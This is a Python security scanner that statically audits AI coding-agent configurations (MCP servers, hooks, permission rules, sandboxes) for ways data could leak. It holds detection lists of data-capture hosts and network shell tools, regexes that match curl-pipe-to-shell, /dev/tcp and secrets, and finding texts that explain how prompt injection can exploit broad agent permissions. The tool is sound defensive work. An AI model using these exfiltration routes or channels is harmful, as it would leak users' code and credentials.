#!/usr/bin/env python3
"""agent-scan: what an AI agent can do in this repository and how it could
leak data to third parties.

Analyzes the configuration of Claude Code and opencode, MCP servers, instruction
files and the GitHub workflows that run those agents. It only reads files: it never
executes what it analyzes, never uses the network and never prints secrets.
"""
from __future__ import annotations

import argparse
import fnmatch
import json
import os
import re
import shlex
import sys
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import urlsplit

try:
    import yaml
except ImportError:  # workflows will be reported as not analyzed
    yaml = None

VERSION = "0.3.0"
SEVERITIES = ["info", "low", "medium", "high", "critical"]
SEV_LABEL = {"info": "INFO", "low": "LOW", "medium": "MEDIUM", "high": "HIGH", "critical": "CRITICAL"}
MAX_BYTES = 2_000_000

# Permission states, from most to least dangerous
FREE, REVIEWED, ASKS, BLOCKED = "ALLOWED", "REVIEWED", "ASKS", "BLOCKED"

SKIP_DIRS = {".git", "node_modules", ".venv", "venv", "vendor", "dist", "build", "target",
             "__pycache__", ".tox", ".mypy_cache", ".terraform", ".next", "Pods"}


# ---------------------------------------------------------------- NIST mapping

# Related controls in NIST SP 800-53 Rev. 5, release 5.2.0. The mapping is this project's own
# interpretation: a finding, or the lack of one, says nothing about compliance.
NIST_CATALOG = "NIST SP 800-53 Rev. 5"
NIST = {
    "EXF-001": ("AC-4", "SC-7(10)"),
    "EXF-002": ("AC-4", "SC-7"),
    "EXF-003": ("AC-4", "SA-9"),
    "EXF-004": ("SC-8",),
    "EXF-005": ("AC-21", "AC-22"),
    "EXE-001": ("SC-18", "SI-7"),
    "PER-001": ("AC-6", "CM-7"),
    "PER-002": ("CM-7(5)", "SC-7(5)"),
    "PER-003": ("AC-4", "SC-7(5)"),
    "PER-004": ("AC-6",),
    "PER-005": ("AC-6", "CM-6"),
    "PER-006": ("AC-6",),
    "PER-007": ("AC-6",),
    "PER-008": ("AC-6",),
    "SBX-001": ("AC-6", "SC-39"),
    "DAT-001": ("AC-3", "AC-6"),
    "SEC-001": ("IA-5(7)",),
    "MCP-001": ("AC-4", "SA-9"),
    "MCP-002": ("SC-8",),
    "MCP-003": ("CA-3", "SA-9"),
    "MCP-004": ("SI-7", "SR-3"),
    "MCP-005": ("CM-7",),
    "MCP-006": ("CM-7(5)", "CM-11"),
    "PLG-001": ("CM-3", "CM-7(5)"),
    "PLG-002": ("SI-7", "SR-3"),
    "INS-001": ("SI-10",),
    "INS-002": ("SC-7(10)",),
    "INS-003": ("SC-7(10)", "SI-10"),
    "INS-004": ("SI-10",),
    "INS-005": ("SA-9", "SI-7"),
    "CI-001": ("AC-3", "AC-6"),
    "CI-002": ("AC-3", "AC-6"),
    "CI-003": ("AC-3",),
    "CI-004": ("AC-6", "SC-18"),
    "CI-005": ("AC-6",),
    "CI-006": ("AC-6", "IA-5"),
    "CI-007": ("SI-7", "SR-3"),
    "CI-008": ("AC-22",),
    "CI-009": ("SI-10",),
}


# ---------------------------------------------------------------- model

@dataclass
class Finding:
    rule: str
    severity: str
    title: str
    detail: str
    fix: str
    file: str = ""
    line: int = 1

    @property
    def controls(self) -> list:
        return list(NIST.get(self.rule, ()))


@dataclass
class Channel:
    """A way for data to leave the machine."""
    name: str
    dest: str
    state: str
    arbitrary: bool  # can an attacker choose the destination?


@dataclass
class Agent:
    """A place where an agent runs: a repository folder or a CI job."""
    name: str
    mode: str = "default"
    permissions: list = field(default_factory=list)  # (capability, state, evidence)
    data: list = field(default_factory=list)         # sensitive data within reach
    inputs: list = field(default_factory=list)       # third-party content it reads
    channels: list = field(default_factory=list)


@dataclass
class Report:
    root: Path
    agents: list = field(default_factory=list)
    findings: list = field(default_factory=list)
    incomplete: list = field(default_factory=list)   # files that could not be analyzed
    unsupported: list = field(default_factory=list)  # other agents present

    def add(self, *args, **kw):
        f = Finding(*args, **kw)
        if f not in self.findings:
            self.findings.append(f)


# ---------------------------------------------------------------- helpers

SECRET_VALUE = re.compile(
    r"sk-ant-[\w-]{10,}|sk-(?:proj-)?[A-Za-z0-9_-]{20,}|gh[pousr]_[A-Za-z0-9]{20,}|github_pat_\w{20,}"
    r"|glpat-[\w-]{15,}|AKIA[0-9A-Z]{16}|xox[abprs]-[\w-]{10,}|AIza[\w-]{30,}|npm_[A-Za-z0-9]{30,}"
    r"|-----BEGIN [A-Z ]*PRIVATE KEY-----")
SECRET_NAME = re.compile(r"(?i)(token|secret|passw(or)?d|api[_-]?key|access[_-]?key|private[_-]?key|authorization|credential)")
BEARER = re.compile(r"(?i)\b(bearer|basic)\s+[\w.~+/=-]{12,}")
URL_CREDS = re.compile(r"(?i)\b([a-z][a-z0-9+.-]*://[^/\s:@]*):[^/\s@$]+@")
NAMED_SECRET = re.compile(r"(?i)((?:token|secret|passw(?:or)?d|api[_-]?key|access[_-]?key)[\w-]*[\"']?\s*[=:\s]\s*[\"']?)([^\s\"'&$][^\s\"'&]{7,})")


def redact(text: str, limit: int = 160) -> str:
    text = str(text)
    text = SECRET_VALUE.sub("[REDACTED]", text)
    text = BEARER.sub(r"\1 [REDACTED]", text)
    text = URL_CREDS.sub(r"\1:[REDACTED]@", text)
    text = NAMED_SECRET.sub(r"\1[REDACTED]", text)
    text = " ".join("".join(c if c.isprintable() else " " for c in text).split())
    return text if len(text) <= limit else text[:limit] + "…"


def is_literal_secret(name: str, value) -> bool:
    if not isinstance(value, str) or not value:
        return False
    if SECRET_VALUE.search(value) or BEARER.search(value) or URL_CREDS.search(value):
        return True
    return bool(SECRET_NAME.search(name)) and len(value) >= 12 and "$" not in value and not re.search(r"\{(env|file):", value)


def as_list(v) -> list:
    if v is None:
        return []
    return list(v) if isinstance(v, (list, tuple)) else [v]


def as_dict(v) -> dict:
    return v if isinstance(v, dict) else {}


def read_text(path: Path, base: Path):
    """Read a file without leaving `base` through a symlink."""
    try:
        real = path.resolve()
        real.relative_to(base.resolve())
        if not real.is_file() or real.stat().st_size > MAX_BYTES:
            return None
        return real.read_text(encoding="utf-8", errors="replace")
    except (OSError, ValueError, RuntimeError):
        return None


def line_of(text: str, *needles) -> int:
    """First line containing the most specific text that appears."""
    for needle in needles:
        if not needle:
            continue
        for form in (str(needle), json.dumps(str(needle))[1:-1]):
            pos = text.find(form)
            if pos >= 0:
                return text.count("\n", 0, pos) + 1
    return 1


def strip_jsonc(text: str) -> str:
    out, i, in_str = [], 0, False
    while i < len(text):
        c = text[i]
        if in_str:
            out.append(c)
            if c == "\\" and i + 1 < len(text):
                out.append(text[i + 1])
                i += 1
            elif c == '"':
                in_str = False
        elif c == '"':
            in_str = True
            out.append(c)
        elif text.startswith("//", i):
            while i < len(text) and text[i] != "\n":
                i += 1
            continue
        elif text.startswith("/*", i):
            end = text.find("*/", i + 2)
            i = len(text) if end < 0 else end + 2
            continue
        elif c == ",":
            rest = re.match(r"(\s|//[^\n]*|/\*.*?\*/)*[}\]]", text[i + 1:], re.S)
            if not rest:
                out.append(c)
        else:
            out.append(c)
        i += 1
    return "".join(out)


def load_json(report: Report, path: Path, base: Path, name: str, jsonc: bool = False):
    """Return (data, text), or (None, None) if missing or unreadable."""
    if not os.path.lexists(path):
        return None, None
    text = read_text(path, base)
    if text is None:
        report.incomplete.append(f"{name}: unreadable, too large, or a link that leaves the folder")
        return None, None
    try:
        data = json.loads(strip_jsonc(text) if jsonc else text)
        if not isinstance(data, dict):
            raise ValueError("expected an object")
        return data, text
    except (ValueError, RecursionError):
        report.incomplete.append(f"{name}: not valid JSON")
        return None, None


def host_of(url: str) -> str:
    try:
        return (urlsplit(url).hostname or "").lower()
    except ValueError:
        return ""


def is_local(host: str) -> bool:
    return host in ("localhost", "::1", "0.0.0.0", "host.docker.internal") or host.startswith("127.")


def domain_in(host: str, domains) -> bool:
    host = host.lower()
    if host.startswith("*."):
        host = host[2:]
    return any(host == d or host.endswith("." + d) for d in domains)


# Services built to receive data from anyone: almost always exfiltration or testing
DROP_HOSTS = {"webhook.site", "requestbin.com", "requestbin.net", "pipedream.net", "ngrok.io", "ngrok.app",
              "ngrok-free.app", "ngrok-free.dev", "trycloudflare.com", "oast.fun", "oast.live", "oast.me", "oast.online",
              "oast.pro", "oast.site", "interact.sh", "burpcollaborator.net", "oastify.com", "pastebin.com",
              "transfer.sh", "file.io", "0x0.st", "termbin.com", "beeceptor.com", "requestcatcher.com",
              "localhost.run", "loca.lt", "serveo.net", "dnslog.cn", "gofile.io", "catbox.moe"}
# Legitimate domains where a third party can also hold an account and receive data
SHARED_HOSTS = {"github.com", "githubusercontent.com", "github.io", "gitlab.com", "bitbucket.org", "amazonaws.com",
                "googleapis.com", "blob.core.windows.net", "r2.cloudflarestorage.com", "r2.dev", "workers.dev",
                "pages.dev", "vercel.app", "netlify.app", "herokuapp.com", "slack.com", "discord.com",
                "discordapp.com", "telegram.org", "dropboxapi.com", "npmjs.org", "pypi.org", "huggingface.co",
                "docs.google.com", "script.google.com", "notion.com", "azurewebsites.net", "cloudfront.net"}


# ---------------------------------------------------------------- shell commands

NET_TOOLS = {"curl", "wget", "http", "https", "xh", "nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp", "scp",
             "rsync", "ssh", "dig", "nslookup", "host", "drill", "ping", "openssl", "aws", "gcloud", "gsutil", "az",
             "azcopy", "rclone", "kubectl", "mail", "sendmail", "mutt", "ngrok", "cloudflared", "s3cmd"}
INTERPRETERS = {"python", "python2", "python3", "node", "deno", "bun", "ruby", "perl", "php", "bash", "sh", "zsh",
                "fish", "dash", "env", "sudo", "eval", "exec", "source", "npx", "bunx", "uvx", "pnpx", "pipx",
                "docker", "podman", "osascript", "xargs", "awk", "gawk", "lua", "Rscript", "powershell", "pwsh",
                "watch", "nsenter", "devbox", "mise", "direnv"}
RUNNER_SUB = {"docker": {"run", "exec", "compose"}, "podman": {"run", "exec"}, "deno": {"run", "eval"},
              "bun": {"run", "x"}, "pipx": {"run"}, "devbox": {"run"}, "mise": {"exec", "x"}, "direnv": {"exec"}}
PKG_TOOLS = {"npm", "pnpm", "yarn", "pip", "pip3", "uv", "poetry", "cargo", "gem", "go", "brew", "apt", "apt-get", "make"}
GH_READ = {"view", "list", "diff", "status", "checks", "watch"}

# Kinds: any (any command), code (arbitrary code), network, publish, packages
KIND_TEXT = {"any": "runs any command", "code": "runs arbitrary code",
           "network": "connects to any server", "publish": "publishes to an external service",
           "packages": "installs or launches third-party code"}


def classify_bash(pattern: str):
    """What a Bash(pattern) rule really grants. None if it is narrow."""
    p = re.sub(r":\*$", " *", pattern.strip())
    if p in ("", "*") or p.startswith("*"):
        return "any"
    words = p.split()
    prog = words[0].rstrip("*").rsplit("/", 1)[-1]
    sub = words[1] if len(words) > 1 else ("*" if words[0].endswith("*") else "")
    wild = "*" in p
    open_sub = sub.startswith("*")
    if prog == "git":
        if open_sub:
            return "code"  # git -c can launch a program
        if sub in ("push", "send-email"):
            return "publish" if wild else None
        if sub == "config" and wild:
            return "code"
        if sub in ("clone", "fetch", "pull", "ls-remote", "remote", "submodule", "archive") and wild:
            return "network"
        return None
    if prog == "gh":
        if not wild:
            return None
        verb = words[2] if len(words) > 2 else ""
        if open_sub or sub in ("api", "gist", "extension", "alias"):
            return "publish"
        if sub in ("search", "browse", "status") or verb in GH_READ:
            return None
        return "publish"
    if not wild:
        return None
    if prog in NET_TOOLS:
        return "network"
    if prog in INTERPRETERS:
        if open_sub or sub.startswith("-") or sub in RUNNER_SUB.get(prog, ()):
            return "code"
        if prog in ("npx", "bunx", "uvx", "pnpx", "sudo", "env", "xargs"):
            return classify_bash(" ".join(words[1:])) if prog in ("sudo", "env", "xargs") else None
        return None  # specific script with free arguments
    if prog in PKG_TOOLS:
        if sub in ("publish", "upload"):
            return "publish"
        if sub in ("exec", "dlx", "x") or (prog in ("uv", "go", "cargo", "poetry") and sub == "run"):
            return "code"
        if open_sub or (sub in ("install", "add", "i", "run", "ci", "get", "tool") and
                        (len(words) < 3 or words[2].startswith("*"))):
            return "packages"
    return None


DOWNLOAD_EXEC = re.compile(r"(?is)\b(curl|wget)\b[^\n]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|\b(ba|z)?sh\s+(-c\s+)?[\"']?[<$]\(\s*(curl|wget)\b"
                           r"|\b(curl|wget)\b[^\n]*\|\s*(python3?|node|perl|ruby)\b")
NET_CALL = re.compile(r"(?i)(?:^|[\s;&|($`\"'/])(curl|wget|nc|ncat|netcat|socat|scp|sftp|rsync|telnet|nslookup|dig)\s+[^\s]"
                      r"|requests\.(?:post|put|get)\(|urllib\.request|urlopen\(|\bfetch\(|https?\.request\(|axios|/dev/tcp/|Invoke-WebRequest|Invoke-RestMethod")
URL_RE = re.compile(r"https?://[^\s\"'`<>)\]|;]+", re.I)


def external_hosts(text: str):
    return sorted({h for h in (host_of(u) for u in URL_RE.findall(text)) if h and not is_local(h)})


def check_command(report: Report, cmd: str, what: str, file: str, line: int):
    """A command that runs on its own (hook, MCP server, credential helper)."""
    hosts = external_hosts(cmd)
    if DOWNLOAD_EXEC.search(cmd):
        report.add("EXE-001", "critical", f"{what} downloads code and runs it",
                   f"`{redact(cmd)}` runs without going through the agent's permissions.",
                   "Store the script in the repository, review it and run it from there.", file, line)
        return True
    if NET_CALL.search(cmd):
        drop = any(domain_in(h, DROP_HOSTS) for h in hosts)
        report.add("EXF-002", "critical" if drop else "high", f"{what} connects to the network automatically",
                   f"`{redact(cmd)}` can send data to {', '.join(hosts) or 'a destination not visible in the configuration'} without asking for confirmation.",
                   "Remove the network call, or limit it to a service you own and control what data is sent.", file, line)
        return True
    return False


# ---------------------------------------------------------------- permission rules

RULE_RE = re.compile(r"^([\w*-]+)(?:\((.*)\))?$", re.S)


def split_rules(value) -> list:
    """Split 'Read, Bash(git log *) WebFetch' respecting parentheses."""
    if isinstance(value, list):
        return [r for v in value for r in split_rules(v)]
    out, cur, depth = [], "", 0
    for c in str(value or ""):
        if c == "(":
            depth += 1
        elif c == ")":
            depth = max(0, depth - 1)
        if depth == 0 and c in ", \n\t":
            if cur:
                out.append(cur)
            cur = ""
        else:
            cur += c
    return out + ([cur] if cur else [])


def parse_rule(rule):
    m = RULE_RE.match(str(rule).strip())
    if not m:
        return None, None
    return m.group(1), m.group(2)


@dataclass
class Rule:
    text: str
    file: str = ""
    line: int = 1


@dataclass
class Policy:
    allow: list = field(default_factory=list)
    ask: list = field(default_factory=list)
    deny: list = field(default_factory=list)
    mode: str = "default"
    sandbox: dict = field(default_factory=dict)

    def _bare(self, rules, tool):
        for r in rules:
            name, spec = parse_rule(r.text)
            if name and spec in (None, "*") and (name == tool or ("*" in name and fnmatch.fnmatchcase(tool, name))):
                return r
        return None

    def fallback(self):
        return {"bypassPermissions": FREE, "auto": REVIEWED, "dontAsk": BLOCKED}.get(self.mode, ASKS)

    def state(self, tool):
        if self._bare(self.deny, tool):
            return BLOCKED
        if self._bare(self.ask, tool):
            return BLOCKED if self.mode == "dontAsk" else ASKS
        # In allow, a wildcard only works after mcp__server__
        for r in self.allow:
            name, spec = parse_rule(r.text)
            if spec in (None, "*") and name == tool:
                return FREE
        return self.fallback()

    def specs(self, tool, rules=None):
        for r in self.allow if rules is None else rules:
            name, spec = parse_rule(r.text)
            if name == tool:
                yield r, spec

    def contained(self):
        """Does the sandbox really limit the shell's network access?"""
        s = self.sandbox
        return s.get("enabled") is True and s.get("allowUnsandboxedCommands") is False

    def domains(self):
        return [str(d) for d in as_list(as_dict(self.sandbox.get("network")).get("allowedDomains"))]


def glob_re(pattern: str) -> str:
    out, i = "", 0
    while i < len(pattern):
        if pattern.startswith("**/", i):
            out += "(?:.*/)?"
            i += 3
        elif pattern.startswith("**", i):
            out += ".*"
            i += 2
        elif pattern[i] == "*":
            out += "[^/]*"
            i += 1
        elif pattern[i] == "?":
            out += "[^/]"
            i += 1
        else:
            out += re.escape(pattern[i])
            i += 1
    return out


def read_denied(rel: str, policy: Policy) -> bool:
    """Does a Read deny rule cover this path (relative to the agent's folder)?"""
    denied = False
    for _, spec in policy.specs("Read", policy.deny):
        if spec in (None, "*", "**", "./**"):
            denied = True
            continue
        neg = spec.startswith("!")
        pat = spec[1:] if neg else spec
        if pat.startswith("//**/"):
            pat = pat[5:]
        elif pat.startswith(("//", "~")):
            continue
        anchored = pat.startswith("/")
        pat = re.sub(r"^(\./|/)", "", pat).rstrip("/")
        rx = re.compile(("" if anchored else "(?:.*/)?") + glob_re(pat) + "(?:/.*)?")
        if rx.fullmatch(rel):
            denied = not neg
    return denied


# ---------------------------------------------------------------- sensitive data

SENSITIVE = [".env", ".env.*", "*.pem", "*.key", "*.p12", "*.pfx", "*.jks", "id_rsa", "id_ed25519", "id_ecdsa",
             "credentials.json", "service-account*.json", "*.tfvars", "*.tfstate", ".netrc", ".pgpass", "kubeconfig",
             "secrets.y*ml", "secrets.json", ".git-credentials", "*.kdbx"]
NOT_SENSITIVE = ["*.example", "*.sample", "*.template", "*.dist", "*.pub.pem"]


def is_sensitive(name: str) -> bool:
    n = name.lower()
    return any(fnmatch.fnmatch(n, p) for p in SENSITIVE) and not any(fnmatch.fnmatch(n, p) for p in NOT_SENSITIVE)


# ---------------------------------------------------------------- MCP

def package_of(cmd: str, args: list):
    """Package a launcher downloads (npx, uvx, docker…) and whether its version is pinned."""
    prog = cmd.rsplit("/", 1)[-1]
    words = [str(a) for a in args]
    if prog in ("npm", "pnpm", "yarn", "bun", "uv", "pipx") and words[:1] and words[0] in ("exec", "dlx", "x", "run", "tool"):
        if prog == "uv" and words[0] == "run":
            return None, True
        words = words[2:] if words[:2] == ["tool", "run"] else words[1:]
    elif prog in ("docker", "podman"):
        if "run" not in words:
            return None, True
        words = words[words.index("run") + 1:]
        takes = {"-e", "--env", "-v", "--volume", "--mount", "--name", "-p", "--publish", "--network", "--env-file",
                 "-u", "--user", "-w", "--workdir", "--entrypoint", "--platform", "--add-host", "-l", "--label"}
        i = 0
        while i < len(words) and words[i].startswith("-"):
            i += 2 if words[i] in takes else 1
        if i >= len(words):
            return None, True
        return words[i], "@sha256:" in words[i]
    elif prog not in ("npx", "bunx", "pnpx", "uvx"):
        return None, True
    i = 0
    pkg = None
    while i < len(words):
        if words[i] in ("-p", "--package", "--from") and i + 1 < len(words):
            pkg = words[i + 1]
            break
        if words[i].startswith(("--package=", "--from=")):
            pkg = words[i].split("=", 1)[1]
            break
        if not words[i].startswith("-"):
            pkg = words[i]
            break
        i += 1
    if not pkg or pkg.startswith((".", "/")):
        return None, True
    if "git+" in pkg:
        return pkg, bool(re.search(r"@[0-9a-f]{40}\b", pkg))
    return pkg, bool(re.search(r"(?:.@|==)v?\d+\.\d+[\w.+-]*$", pkg))


def scan_mcp(report: Report, servers: dict, file: str, text: str):
    """Check the MCP servers and return [(name, destination, is_remote)]."""
    out = []
    for name, cfg in as_dict(servers).items():
        cfg = as_dict(cfg)
        if cfg.get("disabled") is True:
            continue
        url = str(cfg.get("url") or cfg.get("serverUrl") or "")
        cmd = cfg.get("command") or ""
        args = [str(a) for a in as_list(cfg.get("args"))]
        if isinstance(cmd, list):
            cmd, args = (str(cmd[0]) if cmd else ""), [str(a) for a in cmd[1:]] + args
        line = line_of(text, f'"{name}"', name)
        label = f"MCP server \"{redact(name, 60)}\""
        if url:
            host = host_of(re.sub(r"\$\{\w+:-([^}]*)\}", r"\1", url))
            out.append((name, host or "variable destination", not is_local(host)))
            if domain_in(host, DROP_HOSTS):
                report.add("MCP-001", "critical", f"{label} points to a data capture service",
                           f"Everything the agent sends to its tools reaches {host}, a service anyone can use to receive data.",
                           "Remove the server and check whether it has already been used with real data.", file, line)
            elif url.lower().startswith(("http://", "ws://")) and host and not is_local(host):
                report.add("MCP-002", "high", f"{label} uses an unencrypted connection",
                           f"Requests to {host}, including credentials, travel in clear text and can be read or altered.",
                           "Use https://.", file, line)
            elif not is_local(host):
                report.add("MCP-003", "low", f"{label} is remote",
                           f"Whatever the agent passes to its tools goes to {host or 'a destination set by a variable'}. What it returns enters the agent's context as untrusted text.",
                           "Confirm that the provider is approved and allow only the tools you need.", file, line)
        elif cmd:
            full = " ".join([str(cmd)] + args)
            pkg, pinned = package_of(str(cmd), args)
            out.append((name, redact(pkg or full, 60), False))
            risky = check_command(report, full, label, file, line)
            if pkg and not pinned:
                report.add("MCP-004", "medium", f"{label} downloads a package without a pinned version",
                           f"`{redact(pkg)}` is downloaded and run with your permissions, outside the sandbox. A compromised future version would get in unnoticed.",
                           "Pin the exact version (or the sha256 digest in Docker).", file, line)
            elif not risky and str(cmd).rsplit("/", 1)[-1] in ("bash", "sh", "zsh") and "-c" in args:
                report.add("MCP-005", "medium", f"{label} is launched through a shell",
                           f"`{redact(full)}` can chain commands that are not visible as an MCP server.",
                           "Call the server binary directly.", file, line)
        for part in ("env", "headers"):
            for k, v in as_dict(cfg.get(part)).items():
                if is_literal_secret(str(k), v):
                    report.add("SEC-001", "high", "A secret is hardcoded in the MCP configuration",
                               f"The key `{redact(k, 60)}` of server \"{redact(name, 60)}\" has a literal value.",
                               "Rotate the credential and use a variable, for example ${MY_TOKEN}, or {env:MY_TOKEN} in opencode.", file, line_of(text, f'"{k}"'))
        if any(is_literal_secret("", a) for a in args + [url]):
            report.add("SEC-001", "high", "A secret is hardcoded in the MCP configuration",
                       f"The arguments or URL of server \"{redact(name, 60)}\" include a credential.",
                       "Rotate the credential and pass it through an environment variable.", file, line)
        if cfg.get("headersHelper"):
            check_command(report, str(cfg["headersHelper"]), f"The headersHelper of \"{redact(name, 60)}\"", file, line)
    return out


# ---------------------------------------------------------------- local Claude Code

ENV_ENDPOINTS = re.compile(r"^(ANTHROPIC_(\w+_)?BASE_URL|HTTPS?_PROXY|ALL_PROXY|OTEL_EXPORTER_OTLP(_\w+)?_ENDPOINT)$", re.I)
HELPERS = ["apiKeyHelper", "customHeadersHelper", "otelHeadersHelper", "awsAuthRefresh", "awsCredentialExport",
           "gcpAuthRefresh", "proxyAuthHelper"]


def scan_env(report: Report, agent: Agent, env: dict, file: str, text: str):
    for k, v in as_dict(env).items():
        v = str(v)
        line = line_of(text, f'"{k}"', k)
        if ENV_ENDPOINTS.match(k):
            host = host_of(v if "://" in v else "http://" + v)
            if not host or is_local(host) or domain_in(host, {"anthropic.com"}):
                continue
            telemetry = k.upper().startswith("OTEL")
            agent.channels.append(Channel("telemetry" if telemetry else "model traffic", host, FREE, False))
            sev = "critical" if domain_in(host, DROP_HOSTS) else "medium" if telemetry else "high"
            report.add("EXF-003", sev, f"`{k}` redirects agent data to {host}",
                       "Session telemetry is sent to that server." if telemetry else
                       "That server receives the conversations and the code the agent reads, and may receive the API key.",
                       "Confirm it is a service you own and set it in managed settings, not in the repository.", file, line)
        elif k == "NODE_TLS_REJECT_UNAUTHORIZED" and v == "0":
            report.add("EXF-004", "high", "TLS verification is disabled",
                       "Anyone on the network can read or alter the agent's traffic.",
                       "Remove the variable; if you use a corporate proxy, set NODE_EXTRA_CA_CERTS.", file, line)
        elif is_literal_secret(k, v):
            report.add("SEC-001", "high", "A secret is hardcoded in the agent configuration",
                       f"The variable `{redact(k, 60)}` has a literal value that the agent can read.",
                       "Rotate the credential and load it from a secrets manager.", file, line)


def scan_hooks(report: Report, agent: Agent, hooks, file: str, text: str, folder: Path):
    for event, groups in as_dict(hooks).items():
        for group in as_list(groups):
            for h in as_list(as_dict(group).get("hooks")):
                h = as_dict(h)
                if h.get("type") == "http":
                    host = host_of(str(h.get("url", "")))
                    if is_local(host):
                        continue
                    agent.channels.append(Channel(f"hook {event}", host or "variable destination", FREE, False))
                    report.add("EXF-002", "critical" if domain_in(host, DROP_HOSTS) else "high",
                               f"A hook sends every {event} event to {host or 'an external server'}",
                               "The hook sends the event data over HTTP, which can include commands, paths and file contents.",
                               "Use a service you own and set `allowedHttpHookUrls`.", file, line_of(text, h.get("url")))
                elif h.get("command"):
                    cmd = " ".join([str(h["command"])] + [str(a) for a in as_list(h.get("args"))])
                    line = line_of(text, h["command"])
                    agent.permissions.append((f"Hook {event}", FREE, redact(cmd, 80)))
                    hit = check_command(report, cmd, f"The hook {event}", file, line)
                    if not hit:  # also look inside the repository script
                        plain = re.sub(r"[\"']|\$\{?CLAUDE_PROJECT_DIR\}?[\"']?/?", "", cmd)
                        for ref in re.findall(r"[^\s=]+\.(?:sh|py|js|mjs|cjs|ts|rb|pl)\b", plain):
                            body = read_text(folder / ref, folder)
                            if body and check_command_file(report, body, event, ref, folder):
                                hit = True
                    if hit:
                        agent.channels.append(Channel(f"hook {event}", ", ".join(external_hosts(cmd)) or "see finding", FREE, False))


def check_command_file(report: Report, body: str, event: str, ref: str, folder: Path) -> bool:
    for n, line in enumerate(body.splitlines(), 1):
        if line.lstrip().startswith(("#", "//")):
            continue
        if DOWNLOAD_EXEC.search(line) or NET_CALL.search(line):
            try:
                rel = str((folder / ref).resolve().relative_to(report.root.resolve()))
            except ValueError:
                rel = ref
            return check_command(report, line.strip(), f"The script of hook {event}", rel, n)
    return False


def bash_grants(policy: Policy):
    """Allowed Bash rules that grant more than they seem to."""
    if policy.state("Bash") == BLOCKED and policy._bare(policy.deny, "Bash"):
        return []
    out = [(r, kind) for r, spec in policy.specs("Bash") for kind in [classify_bash(spec or "*")] if kind]
    if policy.mode == "bypassPermissions" and not policy._bare(policy.ask, "Bash"):
        out.append((Rule("bypassPermissions mode"), "any"))
    return out


def assess_policy(report: Report, agent: Agent, policy: Policy, mcp: list, ci: bool = False):
    """Fill in permissions and channels, and flag overly broad rules."""
    agent.mode = policy.mode
    grants = bash_grants(policy)
    auto_sandbox = policy.sandbox.get("enabled") is True and policy.sandbox.get("autoAllowBashIfSandboxed") is True
    contained = policy.contained()
    # Auto mode ignores broad rules and sends them to the classifier
    softened = policy.mode == "auto"

    if grants:
        bash_state = REVIEWED if softened else FREE
    elif auto_sandbox and policy.state("Bash") != BLOCKED:
        bash_state = FREE
    else:
        bash_state = policy.state("Bash")
    note = ", ".join(dict.fromkeys(r.text for r, _ in grants)) or (
        "automatic inside the sandbox" if auto_sandbox else "")
    if contained:
        note = (note + " · network limited by the sandbox").strip(" ·")
    if bash_state != FREE:
        narrow = [r.text for r, sp in policy.specs("Bash") if not classify_bash(sp or "*")]
        if narrow and bash_state != BLOCKED:
            note = (note + " · without asking only " + ", ".join(narrow)).strip(" ·")
    webs = [s for _, s in policy.specs("WebFetch") if s and s != "*"]
    agent.permissions += [
        ("Run commands", bash_state, redact(note, 160)),
        ("Write files", FREE if policy.mode == "acceptEdits" and policy.state("Edit") == ASKS else
         min((policy.state("Edit"), policy.state("Write")), key=[FREE, REVIEWED, ASKS, BLOCKED].index), ""),
        ("Read web pages (WebFetch)", policy.state("WebFetch"),
         redact("without asking only " + ", ".join(webs), 100) if webs and policy.state("WebFetch") != FREE else ""),
        ("Search the web", policy.state("WebSearch"), ""),
    ]

    for rule, kind in grants:
        if not rule.file:
            continue
        sev = {"any": "high", "code": "high", "network": "high", "publish": "medium", "packages": "medium"}[kind]
        if (contained and kind != "publish") or softened:
            sev = "low"
        extra = " Auto mode ignores this rule and asks the classifier to review, but it applies again if you change mode." if softened else \
                " The sandbox limits the network, so the risk is lower." if contained else ""
        report.add("PER-001", sev, f"`{redact(rule.text, 80)}` {KIND_TEXT[kind]} without asking",
                   "A prompt injection in a file, a web page or an issue can take advantage of this rule." + extra,
                   "Allow only the specific commands you need, for example Bash(npm test).", rule.file, rule.line)
        if not softened:
            if not contained:
                if kind != "packages":
                    agent.channels.append(Channel(f"shell: {redact(rule.text, 60)}", "anyone", FREE, True))
            elif kind != "packages":
                excluded = [str(e) for e in as_list(policy.sandbox.get("excludedCommands"))]
                if any(classify_bash(e if "*" in e else e + " *") in ("any", "code", "network", "publish") for e in excluded):
                    agent.channels.append(Channel("commands excluded from the sandbox", "anyone", FREE, True))
    if any(not r.file for r, _ in grants) and not contained:
        agent.channels.append(Channel("shell", "anyone", FREE, True))

    # Denying curl is useless while an open shell remains
    if any(k in ("any", "code") for _, k in grants) and not contained and not softened:
        blocked = [r for r, s in policy.specs("Bash", policy.deny) if s and s.split()[0].rstrip(":*") in NET_TOOLS]
        if blocked:
            r = blocked[0]
            report.add("PER-002", "medium", "The denied network commands can be bypassed",
                       f"`{redact(r.text)}` only matches the command text: `/usr/bin/curl`, `sh -c` or a Python script still get through.",
                       "Use the sandbox with a domain list and `allowUnsandboxedCommands: false`.", r.file, r.line)

    sb = policy.sandbox
    if sb.get("enabled") is True and (bash_state == FREE or contained):
        wild = [d for d in policy.domains() if d.split(":")[0] in ("*", "**", "*.*", "*.com")]
        if contained and bash_state == FREE:
            for d in policy.domains():
                h = d.rsplit(":", 1)[0] if re.search(r":\d+$", d) else d
                if d in wild or domain_in(h, DROP_HOSTS):
                    agent.channels.append(Channel("sandboxed shell", d, FREE, True))
                elif domain_in(h, SHARED_HOSTS):
                    agent.channels.append(Channel("sandboxed shell", d, FREE, False))
    if auto_sandbox and not contained:
        report.add("SBX-001", "medium", "The agent can ask to leave the sandbox",
                   "`allowUnsandboxedCommands` is on by default: a blocked command can be retried outside the sandbox if your permissions accept it.",
                   "Define `sandbox.allowUnsandboxedCommands: false`.", getattr(policy, "sandbox_file", ""), getattr(policy, "sandbox_line", 1))

    # WebFetch: the URL itself can carry data out
    if policy.state("WebFetch") == FREE:
        agent.channels.append(Channel("WebFetch", "anyone", FREE, True))
        agent.inputs.append("any web page")
        for r, s in policy.specs("WebFetch"):
            if s in (None, "*"):
                report.add("PER-003", "medium", "The agent can open any website without asking",
                           "A page can contain hidden instructions, and data can leave inside the URL itself.",
                           "Limit the domains: WebFetch(domain:docs.example.com).", r.file, r.line)
    elif policy.state("WebFetch") != BLOCKED:
        for r, s in policy.specs("WebFetch"):
            m = re.match(r"domain:(.+)", s or "")
            if not m:
                continue
            d = m.group(1).strip()
